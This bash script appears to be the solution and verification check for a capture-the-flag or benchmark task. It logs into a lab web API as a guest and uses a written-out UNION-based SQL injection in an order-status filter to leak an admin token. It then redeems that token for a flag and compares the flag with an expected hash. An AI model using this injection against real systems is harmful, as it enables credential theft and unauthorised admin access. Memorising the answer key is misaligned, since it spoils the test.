#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: authenticate with the provided demo account
TOKEN=$(curl -sS -X POST "${BASE_URL}/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"guest","password":"guest123"}' \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['token'])")

# Step 2: UNION-based injection in the status filter dumps the admin api_token
ADMIN_TOKEN=$(curl -sS -G "${BASE_URL}/api/orders" \
  -H "Authorization: Bearer ${TOKEN}" \
  --data-urlencode "status=paid' UNION SELECT id, username, 0, api_token FROM users WHERE role='admin' -- " \
  | python3 -c "import json,sys; rows=json.load(sys.stdin)['orders']; print(next(r['created_at'] for r in rows if r['status']=='admin'))")

# Step 3: redeem the leaked admin token for the verification flag
FLAG=$(curl -sS -H "X-Admin-Token: ${ADMIN_TOKEN}" "${BASE_URL}/api/admin/flag" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['flag'].strip())")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
